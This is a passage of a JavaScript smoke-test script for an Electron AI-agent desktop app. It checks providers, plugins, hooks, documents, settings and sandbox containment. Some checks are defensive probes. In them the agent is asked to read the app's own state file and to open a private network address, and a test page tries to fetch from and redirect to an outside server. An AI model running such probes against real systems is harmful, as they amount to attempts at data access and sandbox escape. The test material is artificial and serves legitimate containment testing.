        return Boolean(test());
      };
      const setValue = (selector, value) => {
        const node = document.querySelector(selector);
        node.value = value;
        node.dispatchEvent(new Event('input', { bubbles: true }));
      };
      const lastAssistant = (task) => {
        const last = task && task.messages[task.messages.length - 1];
        return last && last.role === 'assistant' ? String(last.text || '') : '';
      };
      const textOf = (reply) => (reply && reply.ok ? String(reply.data.text || '')
        : (reply && reply.error ? 'error ' + reply.error.code + ': ' + reply.error.message : 'no reply'));
      const send = (requestId, folder, content) => api.provider.send({ requestId, folder, messages: [{ role: 'user', content }] });
      // Each section on its own: one that throws is recorded and the next still runs.
      const section = async (name, run) => {
        try { values[name] = await run(); } catch (error) { values.sections[name] = String((error && error.stack) || error).slice(0, 600); }
      };
      // The permission for one section, then back to what it was.
      const withPermission = async (permission, run) => {
        const before = await api.store.get('settings');
        await api.store.set('settings', { ...(before || {}), permission, startInPlan: false, ...(permission === 'bypass' ? { bypassConsent: true } : {}) });
        try { return await run(); } finally { await api.store.set('settings', before || {}); }
      };
      // A prompt no section expects is allowed once, as a user would, and its title is kept.
      const allowPrompts = setInterval(() => {
        if (!document.querySelector('#tool-approval-dialog')?.open) return;
        values.asked.push(document.querySelector('#approval-title')?.textContent || '');
        document.querySelector('#approval-once')?.click();
      }, 100);
      try {
        // The e2e flow cleared the provider: the stub again.
        await section('provider', async () => {
          const found = await api.provider.discover({ kind: 'custom', baseUrl: BASE });
          const saved = found && found.ok ? await api.provider.save({ kind: 'custom', baseUrl: BASE, model: 'smoke-model', models: found.data.models }) : found;
          await app.loadProvider();
          return { saved: Boolean(saved && saved.ok) };
        });

        // One agent: the window names no other one and offers no choice between two. A new chat stores
        // none; a chat of an earlier version keeps the product it was started in, and its request says so.
        await section('products', async () => {
          await app.openWorkspaceAt(DIR.product);
          app.newChat({ folder: app.rootFolder() });
          const name = document.querySelector('#welcome-title')?.textContent || '';
          const choices = document.querySelectorAll('.mode-btn, .product-btn, #mode-chip, #statusbar-mode, #tag-row, .task-product-tag').length;
          const ask = async (task, before) => {
            setValue('#chat-input', '[smoke:product] Which product is this?');
            await until(() => !document.querySelector('#send-btn').disabled, 3000);
            document.querySelector('#send-btn').click();
            await until(() => task.messages.length > before + 1 && lastAssistant(task).startsWith('product:') && !app.replies.has(task.id), 12000);
            return lastAssistant(task);
          };
          const fresh = app.currentTask();
          const freshReply = await ask(fresh, 0);
          const freshStored = fresh.mode || '';
          // The same chat as beta 12 would have saved it in Code.
          fresh.mode = 'coding';
          const oldReply = await ask(fresh, 2);
          return { name, choices, freshReply, freshStored, oldReply, oldStored: fresh.mode || '' };
        });

        // The window's frame: tabs, Home, one section of Settings at a time, the Add-ons tabs and
        // the side panel, by the controls a user has.
        await section('shell', async () => {
          const visible = (selector) => Boolean(document.querySelector(selector)?.getClientRects().length);
          const titles = () => [...document.querySelectorAll('#tabs .tab')].map((tab) => tab.dataset.taskId);
          const kept = app.currentTask();
          app.newChat({ folder: app.rootFolder() });
          const draft = app.currentTask();
          document.querySelector('#new-task-btn').click();
          const oneDraft = app.currentTask() === draft && titles().filter((id) => id === draft.id).length === 1;
          const twoTabs = titles().includes(kept.id) && document.querySelector('.tab.is-front')?.dataset.taskId === draft.id;
          // Closing the tab of a chat leaves the chat on Home, and a click there opens it again.
          document.querySelector('.tab[data-task-id="' + kept.id + '"] .tab-close').click();
          const closed = !titles().includes(kept.id) && app.tasks.includes(kept);
          document.querySelector('#home-btn').click();
          const home = visible('#view-home') && !visible('#view-chat') && !visible('#side-panel');
          const row = document.querySelector('#tasks-list .task-item[data-task-id="' + kept.id + '"]');
          const listed = Boolean(row?.getClientRects().length);
          row?.click();
          const reopened = document.querySelector('.tab.is-front')?.dataset.taskId === kept.id && visible('#view-chat');
          // Settings shows the section that was picked, under its name, and no other.
          document.querySelector('#home-btn').click();
          document.querySelector('.sidebar-item[data-view="settings"]').click();
          document.querySelector('[data-settings-link="long-chats"]').click();
          const sections = [...document.querySelectorAll('[data-settings]')].filter((node) => node.getClientRects().length).map((node) => node.dataset.settings).join(',');
          const settingsTitle = document.querySelector('#more-title').textContent;
          document.querySelector('.settings-home').click();
          const backHome = visible('#view-home');
          document.querySelector('.sidebar-item[data-view="add-ons"]').click();
          const panels = [];
          for (const tab of document.querySelectorAll('[data-addons-tab]')) {
            tab.click();
            panels.push([...document.querySelectorAll('[data-addons-panel]')].filter((node) => node.getClientRects().length).map((node) => node.dataset.addonsPanel).join('+'));
          }
          // The side panel stands beside the chat, one tab at a time, and its button closes it.
          app.openTask(kept.id);
          document.querySelector('#side-btn').click();
          const side = [];
          for (const tab of document.querySelectorAll('.side-tabs [data-side]')) {
            tab.click();
            side.push([...document.querySelectorAll('.side-view')].filter((node) => node.getClientRects().length).map((node) => node.dataset.sideView).join('+'));
          }
          const beside = visible('#view-chat');
          document.querySelector('#side-btn').click();
          const sideClosed = !visible('#side-panel');
          return { oneDraft, twoTabs, closed, home, listed, reopened, sections, settingsTitle, backHome, panels: panels.join(','), side: side.join(','), beside, sideClosed };
        });

        // Google: nothing is connected, and the shipped sign-in slot is empty.
        await section('google', async () => {
          const status = await api.google.status();
          return { ok: Boolean(status && status.ok), hosted: status && status.ok ? status.data.hosted : null,
            counts: status && status.ok ? JSON.stringify(status.data.toolCounts) : '', raw: JSON.stringify(status).slice(0, 300) };
        });

        // Add-ons: the list, one switched off for every chat and on again, and nothing else let in.
        await section('addOns', async () => {
          const row = async () => ((await api.addOns.list()).data || []).find((item) => item.id === 'documents') || {};
          let told = 0;
          const off = api.addOns.onChanged(() => { told += 1; });
          const ids = ((await api.addOns.list()).data || []).map((item) => item.id).join();
          const before = await row();
          await api.addOns.set({ id: 'documents', on: false });
          const during = await row();
          const refusedText = textOf(await send('smoke-add-on-off', DIR.product, '[smoke:add-on-off] write one.docx'));
          await api.addOns.set({ id: 'documents', on: true });
          const after = await row();
          const bad = await api.addOns.set({ id: '../x', on: true });
          const empty = await api.addOns.set({ id: 'documents' });
          const direct = await api.store.set('addOnSettings', { off: [], always: [] });
          await sleep(100);
          off();
          return { ids, on: [before.on, during.on, after.on].join(), tokens: before.tokens, refused: bad?.error?.code + ',' + empty?.error?.code, direct, told, refusedText };
        });

        // A project skill: in Settings, as /smoke-skill, in the instructions and loaded by the model.
        await section('skill', async () => {
          await app.openWorkspaceAt(DIR.skill);
          const listed = await api.skills.list({ folder: DIR.skill });
          const project = listed && listed.ok ? (listed.data.scopes || []).find((scope) => scope.scope === 'project') : null;
          const slash = await api.slash.list({ folder: DIR.skill });
          const reply = await send('smoke-skill', DIR.skill, '[smoke:skill] Please use the smoke skill.');
          return {
            inPreferences: Boolean(project && project.skills.some((skill) => skill.name === 'smoke-skill' && skill.enabled)),
            slashSkill: Boolean(slash && slash.ok && (slash.data.commands || []).some((command) => command.name === 'smoke-skill' && command.source === 'skill')),
            text: textOf(reply),
            calls: reply && reply.ok ? (reply.data.toolCalls || []).map((item) => item.server + '.' + item.tool + ':' + item.ok).join(',') : '',
          };
        });

        // Project hooks: waiting until allowed; then SessionStart and PostToolUseFailure fire.
        await section('hooks', async () => {
          await app.openWorkspaceAt(DIR.hooks);
          const before = await api.hooks.list({ folder: DIR.hooks });
          const project = before && before.ok ? before.data.scopes.find((scope) => scope.scope === 'project') : null;
          const approved = project ? await api.hooks.approve({ folder: DIR.hooks, hash: project.hash }) : null;
          const after = await api.hooks.list({ folder: DIR.hooks });
          const projectAfter = after && after.ok ? after.data.scopes.find((scope) => scope.scope === 'project') : null;
          const reply = await send('smoke-hooks', DIR.hooks, '[smoke:hooks] Please read a file that is not there.');
          return {
            pendingBefore: Boolean(project && project.pending),
            events: project ? project.hooks.map((hook) => hook.event).join(',') : '',
            approvedOk: Boolean(approved && approved.ok),
            approvedAfter: Boolean(projectAfter && projectAfter.approved),
            text: textOf(reply),
          };
        });

        // A plugin from a local folder (the fixture): its command and skill at once, its hook only
        // once allowed; removed at the end.
        await section('plugin', async () => {
          const installed = await api.plugins.install({ type: 'folder' });
          const plugin = installed && installed.ok ? installed.data.plugin : null;
          const listed = await api.plugins.list();
          const inList = listed && listed.ok ? listed.data.plugins.find((item) => item.name === 'smoke-plugin') : null;
          await app.openWorkspaceAt(DIR.product);
          const waiting = await send('smoke-plugin-waiting', DIR.product, '[smoke:plugin-hook] Did the plugin hook speak?');
          const slash = await api.slash.list({ folder: DIR.product });
          const allowed = plugin ? await api.plugins.approveHooks({ name: plugin.name, hash: plugin.hooks.hash }) : null;
          const relisted = await api.plugins.list();
          const allowedView = relisted && relisted.ok ? relisted.data.plugins.find((item) => item.name === 'smoke-plugin') : null;
          const running = await send('smoke-plugin-allowed', DIR.product, '[smoke:plugin-hook] Did the plugin hook speak?');
          const removed = plugin ? await api.plugins.remove({ name: plugin.name }) : null;
          const afterRemove = await api.plugins.list();
          return {
            installed: plugin ? {
              name: plugin.name, enabled: plugin.enabled, commands: plugin.commands.map((command) => command.name).join(','),
              skills: plugin.skills.join(','), hookEvents: plugin.hooks.list.map((hook) => hook.event).join(','), pending: plugin.hooks.pending,
            } : textOf(installed),
            listedPending: Boolean(inList && inList.hooks.pending),
            pluginCommand: Boolean(slash && slash.ok && (slash.data.commands || []).some((command) => command.name === 'smoke-plugin:hello' && command.source === 'plugin')),
            waitingText: textOf(waiting),
            allowedOk: Boolean(allowed && allowed.ok),
            approvedAfter: Boolean(allowedView && allowedView.hooks.approved),
            runningText: textOf(running),
            removed: Boolean(removed && removed.ok && afterRemove && afterRemove.ok && !afterRemove.data.plugins.some((item) => item.name === 'smoke-plugin')),
          };
        });

        // Documents (Bypass, so the writes do not ask): four files written, read back, in the changes.
        await section('documents', async () => withPermission('bypass', async () => {
          await app.openWorkspaceAt(DIR.documents);
          const reply = await send('smoke-documents', DIR.documents, '[smoke:documents] Please write a Word, an Excel, a PowerPoint and a PDF file, then read them back.');
          const files = reply && reply.ok && reply.data.changes ? reply.data.changes.files || [] : [];
          return { text: textOf(reply), changes: files.map((file) => file.path + ':' + (file.binary ? 'binary' : 'text')).sort().join(',') };
        }));

        // The app's own data: a folder whose link leads to this run's profile; the state file
        // there is refused (Plan, so nothing is written in that folder).
        await section('appData', async () => withPermission('plan', async () => {
          await app.openWorkspaceAt(DIR.appData);
          const reply = await send('smoke-app-data', DIR.appData, '[smoke:app-data] Please read the app state.');
          return { text: textOf(reply) };
        }));

        // The browser: a page on loopback opens and reads; a private address is refused.
        await section('browser', async () => {
          await app.openWorkspaceAt(DIR.browser);
          const reply = await send('smoke-browser', DIR.browser, '[smoke:browser] Please open http://127.0.0.1:${port}/smoke-page in the browser, read it, then try http://10.0.0.1/ too.');
          const state = await api.browser.get();
          // Then its tabs and its window close (switching the browser off closes them all), so no
          // later check runs next to it; it is switched back on as it was.
          const wasEnabled = Boolean(state && state.ok && state.data.enabled);
          await api.browser.setEnabled(false);
          let off = null;
          for (let waited = 0; waited < 3000; waited += 100) {
            off = await api.browser.get();
            if (off && off.ok && off.data.tabs === 0 && off.data.open === false) break;
            await sleep(100);
          }
          await api.browser.setEnabled(wasEnabled);
          return { text: textOf(reply), state: state && state.ok ? state.data : null,
            closed: Boolean(off && off.ok && off.data.tabs === 0 && off.data.open === false) };
        });

        // Background replies: a reply the window lets go of (background:detached, as it answers
        // main's question when it closes) is saved by main, which says so on the reply
        // (savedByMain) and tells the window (background:finished); one it keeps is not; an
        // unknown id is let go of by nobody. Window closes, hand-backs (retaken) and re-attaching
        // (shown) need the window to close and are not run here.
        await section('background', async () => {
          await app.openWorkspaceAt(DIR.product);
          const finished = [];
          const stopListening = api.background.onFinished((event) => finished.push(event && event.requestId));
          try {
            const attached = await api.background.attach();
            const unknown = await api.background.detached({ token: 'smoke-no-question', requestIds: ['smoke-not-a-reply'] });
            const kept = await send('smoke-background-kept', DIR.product, 'Say hello.');
            const running = send('smoke-background-let-go', DIR.product, 'slow stream please');
            let letGo = null;
            for (let waited = 0; waited < 3000; waited += 100) {
              await sleep(100);
              letGo = await api.background.detached({ token: 'smoke-no-question', requestIds: ['smoke-background-let-go'] });
              if (letGo && letGo.ok && (letGo.data.detached || []).length) break;
            }
            const reply = await running;
            await until(() => finished.includes('smoke-background-let-go'), 3000);
            return {
              attached: Boolean(attached && attached.ok && Array.isArray(attached.data.replies) && Array.isArray(attached.data.approvals)),
              unknown: unknown && unknown.ok ? JSON.stringify(unknown.data) : textOf(unknown),
              keptSaved: Boolean(kept && kept.ok && kept.data.savedByMain === true), keptOk: Boolean(kept && kept.ok),
              letGo: letGo && letGo.ok ? JSON.stringify(letGo.data) : textOf(letGo),
              savedByMain: Boolean(reply && reply.ok && reply.data.savedByMain === true), text: textOf(reply),
              finished: finished.join(','),
            };
          } finally {
            stopListening();
          }
        });

        // "Schedule" on Home and on its page, wherever automations show.
        await section('wording', async () => {
          const texts = {
            sidebar: (document.querySelector('.sidebar-item[data-view="automation"]')?.textContent || '').trim(),
            prefs: document.querySelector('#automations-pref-title')?.textContent || '',
            background: document.querySelector('#automations-background-label')?.textContent || '',
            page: document.querySelector('#automation-title')?.textContent || '',
          };
          const view = document.querySelector('#view-automation')?.textContent || '';
          return { ...texts, oldWord: /\\bAutomations?\\b/.test([...Object.values(texts), view].join(' ')) };
        });

        // Settings: the choices drawn by a script reach the saved settings, and the search opens a setting.
        await section('settingsPages', async () => {
          const before = await api.store.get('settings') || {};
          const saved = async () => { await app.saveQueue; return await api.store.get('settings') || {}; };
          // A change is saved a moment after the click: read until it is there.
          const savedAs = async (test) => {
            for (let left = 100; ; left -= 1) {
              const now = await saved();
              if (test(now) || !left) return now;
              await new Promise((resolve) => setTimeout(resolve, 50));
            }
          };
          app.showView('settings', 'long-chats');
          document.querySelector('#compact-tokens [data-value="200000"]').click();
          const tokens = (await savedAs((now) => now.compactTokens === 200000)).compactTokens;
          document.querySelector('#auto-compact-toggle').click();
          const waits = [...document.querySelectorAll('#compact-tokens button')].every((node) => node.disabled);
          document.querySelector('#auto-compact-toggle').click();
          document.querySelector('#compact-tokens [data-value="400000"]').click();
          document.querySelector('#start-in-plan-toggle').click();
          await savedAs((now) => now.newChatsInPlan === true && now.compactTokens === 400000);
          document.querySelector('#permission-choice [data-value="manual"]').click();
          const both = await savedAs((now) => now.permission === 'manual' && now.newChatsInPlan === true);
          document.querySelector('#permission-choice [data-value="basic"]').click();
          await savedAs((now) => now.permission === 'basic' && now.newChatsInPlan === true);
          document.querySelector('#start-in-plan-toggle').click();
          const back = await savedAs((now) => now.newChatsInPlan !== true);
          app.toggleSearch(true);
          const field = document.querySelector('#search-input');
          field.value = 'compaction';
          app.renderSearch();
          const hit = document.querySelector('#search-results [data-resource-kind="setting"]');
          const id = hit?.dataset.resourceId || '';
          app.openSearchResult(hit);
          const opened = document.querySelector('#more-title').textContent;
          await api.store.set('settings', { ...(await saved()), permission: before.permission || 'basic' });
          app.switchView('chat');
          return { tokens, waits, both: both.permission + ',' + both.newChatsInPlan, back: back.permission + ',' + back.newChatsInPlan + ',' + back.compactTokens, id, opened };
        });

        // Updates: the card, and a view that says how Update now would install (nothing found yet).
        await section('updates', async () => {
          const view = await api.updates.get();
          return { ok: Boolean(view && view.ok), hasMethod: Boolean(view && view.ok && 'method' in view.data),
            method: view && view.ok ? view.data.method : 'none', current: view && view.ok ? view.data.current : '', status: view && view.ok ? view.data.status : '' };
        });

        // The Linux sandbox guard's notice: listed through its channel, hidden while nothing waits.
        await section('guard', async () => {
          const list = await api.sandboxGuard.list();
          const info = await api.jobs.info();
          return {
            listOk: Boolean(list && list.ok && Array.isArray(list.data)), count: list && list.ok && Array.isArray(list.data) ? list.data.length : -1,
            noticeHidden: Boolean(document.querySelector('#guard-notice')?.hidden),
            sandboxReason: info && info.ok ? String(info.data.sandboxReason || '') : '',
            unavailableShown: Boolean(document.querySelector('#sandbox-unavailable') && !document.querySelector('#sandbox-unavailable').hidden),
          };
        });

        // macOS: a sandboxed command cannot reach the stand-in tmux socket; the project's own works.
        if (${JSON.stringify(sockets)}) {
          await section('sockets', async () => withPermission('bypass', async () => {
            await app.openWorkspaceAt(DIR.sockets);
            const reply = await send('smoke-sockets', DIR.sockets, '[smoke:sockets] Please try the two sockets.');
            return { text: textOf(reply) };
          }));
        }
      } finally {
        clearInterval(allowPrompts);
        await api.provider.clear();
      }
      return values;
    })()`);
  } catch (error) {
    out.error = String((error && error.stack) || error).slice(0, 800);
  } finally {
    electron.dialog.showOpenDialog = showOpenDialog;
    clearInterval(helperWatch);
    out.parserInMain = Boolean(require.cache[parserFile]);
    if (savedTmux === undefined) delete process.env.TMUX_TMPDIR;
    else process.env.TMUX_TMPDIR = savedTmux;
    for (const server of servers) server.close();
  }
  // The Linux sandbox guard's notice (src/sandbox-guard-ui.js): main tells the window about a
  // listed item on the guard's own channel (sandboxGuard:changed, as lib/sandbox-guard.cjs's
  // changes reach it, main.js); the notice shows it with its two choices, then hides again for an
  // empty list. Only when the guard listed nothing (its real list is put back by the empty one).
  // Main's half (what the guard lists) needs a sandboxed command on Linux and is not run here.
  const guardCount = out.values && out.values.guard ? out.values.guard.count : -1;
  if (guardCount === 0) {
    const readNotice = (shown) => win.webContents.executeJavaScript(`(async () => {
      const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
      const box = () => document.querySelector('#guard-notice');
      for (let waited = 0; waited < 3000 && box() && box().hidden === ${shown}; waited += 50) await sleep(50);
      const node = box();
      return node ? {
        hidden: node.hidden, text: node.querySelector('.guard-notice-text')?.textContent || '',
        buttons: [...node.querySelectorAll('button')].map((button) => button.textContent + ':' + (button.disabled ? 'off' : 'on')).join(','),
      } : null;
    })()`);
    try {
      win.webContents.send('sandboxGuard:changed', [{ kind: 'untrusted', root: path.join(real, 'smoke-guard-folder'), path: '.git/hooks',
        relative: '.git/hooks', source: 'a smoke command', canSetAside: false }]);
      const shown = await readNotice(true);
      win.webContents.send('sandboxGuard:changed', []);
      const cleared = await readNotice(false);
      out.guardNotice = { shown, cleared };
    } catch (error) {
      out.guardNotice = { error: String((error && error.message) || error).slice(0, 300) };
    }
  }
  // The round budget: both products' configured budget is 400 (lib/modes.cjs, read where main
  // reads it); then, for one small reply only, the same table says SMOKE_ROUNDS, and a model that
  // never stops is cut off there with the limit note, the reply's limit and Continue under it.
  // Continue sends the follow-up, which runs to the same limit again.
  const modes = require('../lib/modes.cjs');
  out.roundsDefault = String(modes.MAX_ROUNDS);
  const savedRounds = modes.AGENT.maxRounds;
  try {
    modes.AGENT.maxRounds = SMOKE_ROUNDS;
    out.rounds = await win.webContents.executeJavaScript(`(async () => {
      const api = window.scalemaxAPI;
      const { default: app } = await import('./app.js');
      const BASE = 'http://127.0.0.1:${port}/v1';
      const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
      const until = async (test, ms) => {
        for (let waited = 0; waited < ms && !test(); waited += 50) await sleep(50);
        return Boolean(test());
      };
      const textOf = (message) => String((message && (message.text || message.content)) || '');
      const limited = (task) => task.messages.filter((message) => message.role === 'assistant' && message.limit);
      try {
        const found = await api.provider.discover({ kind: 'custom', baseUrl: BASE });
        if (found && found.ok) await api.provider.save({ kind: 'custom', baseUrl: BASE, model: 'smoke-model', models: found.data.models });
        await app.loadProvider();
        await app.openWorkspaceAt(${JSON.stringify(dirs.rounds)});
        app.newTask({ folder: app.rootFolder() });
        const task = app.currentTask();
        const input = document.querySelector('#chat-input');
        input.value = '[smoke:rounds] Please keep listing the folder until you are stopped.';
        input.dispatchEvent(new Event('input', { bubbles: true }));
        await until(() => !document.querySelector('#send-btn').disabled, 3000);
        document.querySelector('#send-btn').click();
        await until(() => limited(task).length === 1 && document.querySelector('.msg-limit-continue'), 20000);
        const first = limited(task)[0] || null;
        const note = document.querySelector('.msg-limit-text')?.textContent || '';
        const button = document.querySelector('.msg-limit-continue');
        if (button) button.click();
        const continued = await until(() => limited(task).length === 2, 20000);
        const followUp = task.messages.some((message) => message.role === 'user' && /^Continue the task from where you stopped/.test(textOf(message)));
        const hours = document.querySelector('#long-task-hours');
        return {
          text: textOf(first), limit: first ? JSON.stringify(first.limit) : '', note, continueShown: Boolean(button),
          continued, followUp, secondText: textOf(limited(task)[1]),
          hoursValue: hours ? hours.value : '', hoursOptions: hours ? [...hours.options].map((option) => option.value).join(',') : '',
        };
      } finally {
        await api.provider.clear();
      }
    })()`);
  } catch (error) {
    out.roundsError = String((error && error.stack) || error).slice(0, 600);
  } finally {
    modes.AGENT.maxRounds = savedRounds;
  }
  // What the documents look like on disk: a zip for the three Office files, a PDF header.
  for (const kind of ['docx', 'xlsx', 'pptx', 'pdf']) {
    try { out.disk[kind] = fs.readFileSync(path.join(dirs.documents, `smoke.${kind}`)).subarray(0, 4).toString('latin1'); } catch { out.disk[kind] = null; }
  }
  out.disk.stateFileThere = fs.existsSync(path.join(SMOKE_DATA, 'scalemax-state.json'));
  out.disk.tmpNotesWritten = fs.existsSync(tmpNotes);
  // The link goes first, on its own (never what it leads to); the folder only once it is gone.
  let linkGone = !isLink(profileLink);
  if (!linkGone) {
    try { fs.unlinkSync(profileLink); } catch { try { fs.rmdirSync(profileLink); } catch { /* left */ } }
    linkGone = !isLink(profileLink);
  }
  if (!linkGone) delete dirs.appData;
  for (const dir of Object.values(dirs)) removeDir(dir);
  return out;
}

// A page of one line, as a PDF.
function onePagePdf(line) {
  const stream = `BT /F1 14 Tf 20 100 Td (${line}) Tj ET`;
  const body = ['<</Type/Catalog/Pages 2 0 R>>', '<</Type/Pages/Kids[3 0 R]/Count 1>>',
    '<</Type/Page/Parent 2 0 R/MediaBox[0 0 400 200]/Contents 4 0 R/Resources<</Font<</F1 5 0 R>>>>>>',
    `<</Length ${stream.length}>>\nstream\n${stream}\nendstream`, '<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>']
    .map((object, index) => `${index + 1} 0 obj${object}endobj`).join('\n');
  return Buffer.from(`%PDF-1.4\n${body}\ntrailer<</Root 1 0 R>>\n%%EOF\n`, 'latin1');
}

/**
 * The viewer draws a PDF, a Word, an Excel and a PowerPoint file; a web page runs with the files
 * next to it, and reaches neither the app, nor the network (a server of this check counts), nor
 * another address. `dir` is the folder that is open.
 */
async function runFrameChecks(win, dir) {
  const { normalizeDocument } = require('../lib/documents/blocks.cjs');
  const { writeDocx } = require('../lib/documents/docx.cjs');
  const { normalizeWorkbook, writeXlsx } = require('../lib/documents/xlsx.cjs');
  const { normalizePresentation, writePptx } = require('../lib/documents/pptx.cjs');
  let reached = 0;
  const outside = http.createServer((_request, response) => { reached += 1; response.setHeader('access-control-allow-origin', '*'); response.end('reached'); });
  await new Promise((resolve) => outside.listen(0, '127.0.0.1', resolve));
  const away = `http://127.0.0.1:${outside.address().port}/`;
  const save = (name, data) => {
    fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
    fs.writeFileSync(path.join(dir, name), data);
  };
  save('paper.pdf', onePagePdf('Smoke paper'));
  save('letter.docx', await writeDocx(normalizeDocument({ title: 'Smoke letter', blocks: [{ type: 'paragraph', text: 'Dear reader' }] })));
  save('numbers.xlsx', await writeXlsx(normalizeWorkbook({ sheets: [{ name: 'One', rows: [['Smoke cell', 2]] }] })));
  save('talk.pptx', await writePptx(normalizePresentation({ slides: [{ layout: 'title', title: 'Smoke slide' }] })));
  save('site/style.css', 'body { color: rgb(1, 2, 3); }');
  save('site/data.json', '{"word":"beside"}');
  save('site/index.html', `<!doctype html><title>Site</title><link rel="stylesheet" href="style.css"><img src="${away}picture.png"><p>Site</p><script>
    (async () => {
      const ask = (address) => fetch(address).then((answer) => answer.text(), () => 'refused');
      const beside = await ask('data.json');
      window.result = { beside, away: await ask('${away}'), rules: document.styleSheets[0]?.cssRules.length || 0, bridge: typeof window.scalemaxAPI, own: location.origin };
    })();
  </script>`);
  const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
  const inFrame = (frame, code) => frame.executeJavaScript(code).catch(() => null);
  // The frame in the window that says yes to `code`, once there is one.
  async function frameWhere(letter, code) {
    for (let i = 0; i < 150; i += 1) {
      for (const frame of win.webContents.mainFrame.frames) {
        if (!frame.url.startsWith(`scalemax-page://${letter}`)) continue;
        const answer = await inFrame(frame, code);
        if (answer) return { frame, answer };
      }
      await wait(100);
    }
    return { frame: null, answer: null, seen: await Promise.all(win.webContents.mainFrame.frames.map(async (frame) => `${frame.url} ${await inFrame(frame, '`${document.body?.dataset.state} ${document.body?.innerText.slice(0, 200)}`')}`)) };
  }
  const open = (name) => win.webContents.executeJavaScript(`import('./app.js').then(({ default: app }) => app.openFile(${JSON.stringify(name)})).then(Boolean)`);
  const out = { documents: {}, page: null };
  try {
    for (const name of ['paper.pdf', 'letter.docx', 'numbers.xlsx', 'talk.pptx']) {
      await open(name);
      const { answer, seen } = await frameWhere('d', `document.body?.dataset.state === 'ready' && new URLSearchParams(location.search).get('name') === ${JSON.stringify(name)} && { bridge: typeof window.scalemaxAPI }`);
      out.documents[name] = answer || { seen };
    }
    await open('site/index.html');
    await win.webContents.executeJavaScript(`document.querySelector('.ws-preview-toggle')?.click()`);
    const { frame, answer, seen } = await frameWhere('w', 'window.result');
    out.page = answer || { seen };
    if (frame) {
      const before = frame.url;
      await inFrame(frame, `void setTimeout(() => { location.href = ${JSON.stringify(away)}; }, 0)`);
      await wait(500);
      out.page.stayed = frame.url === before && (await inFrame(frame, 'document.title')) === 'Site';
    }
    out.page.reached = reached;
    // Off the network (a proxy that is not there), on it only while a page may use the internet.
    const way = () => win.webContents.session.resolveProxy('https://example.com/');
    const nowhere = 'PROXY 127.0.0.1:1';
    const ask = (name, input) => win.webContents.executeJavaScript(`window.scalemaxAPI.pages.${name}(${JSON.stringify(input)})`);
    const ways = [await way(), await win.webContents.session.resolveProxy(away)];
    const { data: code } = await ask('code', { html: '<p>Code</p>' });
    const { data: connected } = await ask('internet', { token: code.token, on: true });
    const between = await way();
    await ask('close', { token: connected.token });
    for (let i = 0; i < 50 && await way() !== nowhere; i += 1) await wait(100);
    ways.push(await way());
    out.page.ways = { ways, between };
    out.page.offline = ways.every((one) => one === nowhere) && between !== nowhere;
  } finally {
    await new Promise((resolve) => { outside.close(resolve); outside.closeAllConnections(); });
  }
  return out;
}

async function run(win) {
  removeStaleProfiles();
  // A window behind others counts as hidden: Chromium would slow its timers to one per second
  // and pause animation frames, and the timed checks below would race the streams.
  win.webContents.setBackgroundThrottling(false);
  const errors = [];
  const logs = [];
  const { server, port } = await startStubServer();

  win.webContents.on('console-message', (...args) => {
    const event = args[0];
    const fromEvent = event && typeof event === 'object' && 'message' in event;
    const message = fromEvent ? event.message : args[2];
    const level = fromEvent ? event.level : args[1];
    logs.push({ level, message });
    // A web page in a frame (scalemax-page://w…) says what it likes: that its own requests were refused.
    const source = String((fromEvent ? event.sourceId : args[4]) || '');
    if ((level === 'error' || level === 3) && !source.startsWith('scalemax-page://w')) errors.push(message);
  });
  win.webContents.on('preload-error', (_event, preloadPath, error) => {
    errors.push(`preload-error ${preloadPath}: ${error.message}`);
  });
  win.webContents.on('did-fail-load', (_event, code, description, url) => {
    errors.push(`did-fail-load ${code} ${description} ${url}`);
  });
  win.webContents.on('render-process-gone', (_event, details) => {
    errors.push(`render-process-gone ${JSON.stringify(details)}`);
  });

  if (win.webContents.isLoading()) {
    await new Promise((resolve) => win.webContents.once('did-finish-load', resolve));
  }
  // Wait for the renderer to finish init rather than guessing a fixed delay.
  const deadline = Date.now() + 8000;
  while (Date.now() < deadline) {
    const ready = await win.webContents
      .executeJavaScript(`document.body.dataset.appReady === 'true'`)
      .catch(() => false);
    if (ready) break;
    await wait(100);
  }
  await wait(200);

  let probe = null;
  try {
    probe = await win.webContents.executeJavaScript(`(async () => {
      const api = window.scalemaxAPI || {};
      const providerResult = await (api.provider && api.provider.get ? api.provider.get() : Promise.resolve(null));
      const cancelResult = await (api.provider && api.provider.cancel ? api.provider.cancel('smoke') : Promise.resolve(null));
      const reservedKeys = ['provider', 'providerProfiles', 'connectors', 'connectorOAuthClients', 'mcpServers', 'workspaceFolders', 'user'];
      const reserved = {};
      for (const key of reservedKeys) reserved[key] = 'bridge-missing';
      if (api.store && api.store.get) {
        for (const key of reservedKeys) {
          reserved[key] = await api.store.get(key);
        }
      }
      const input = document.querySelector('#chat-input');
      if (input) { input.value = 'hello'; input.dispatchEvent(new Event('input', { bubbles: true })); }
      return {
        hasBridge: Boolean(api.store && api.provider && api.connectors && api.mcp),
        reservedHidden: Object.values(reserved).every((value) => value === undefined),
        providerMethods: ['get','save','test','discover','send','cancel','compact','clear','setModel','refreshModels','onProgress','profiles','selectProfile','renameProfile','removeProfile'].filter((m) => typeof api.provider?.[m] === 'function'),
        workspaceMethods: ['select','current','list','read','find','write','gitStatus','gitDiff','run','cancel'].filter((m) => typeof api.workspace?.[m] === 'function'),
        dialogMethods: ['openFolder','openFile'].filter((m) => typeof api.dialog?.[m] === 'function'),
        connectorMethods: ['list','save','remove','test','fetch','saveOAuthConfig','getOAuthConfig','startOAuth','oauthStatus','disconnectOAuth','cliAvailable','cliConnect','cliWait','cliStatus','cliCancel'].filter((m) => typeof api.connectors?.[m] === 'function'),
        mediaMethods: ['generate','cancel','info','pickImage','importImage','save','saveAll','reveal','copy','drag','onProgress'].filter((m) => typeof api.media?.[m] === 'function'),
        contextControls: ['#image-btn', '#image-row[hidden]', '#mention-menu[hidden]'].every((selector) => Boolean(document.querySelector(selector))),
        approvalMethods: ['onRequest','onClosed','respond'].filter((m) => typeof api.approvals?.[m] === 'function'),
        checkpointMethods: ['get','diff','undo','keep','remove'].filter((m) => typeof api.checkpoints?.[m] === 'function'),
        // Pictures in replies, and what a message offers.
        replyMethods: Object.keys(api.replies || {}).join(','),
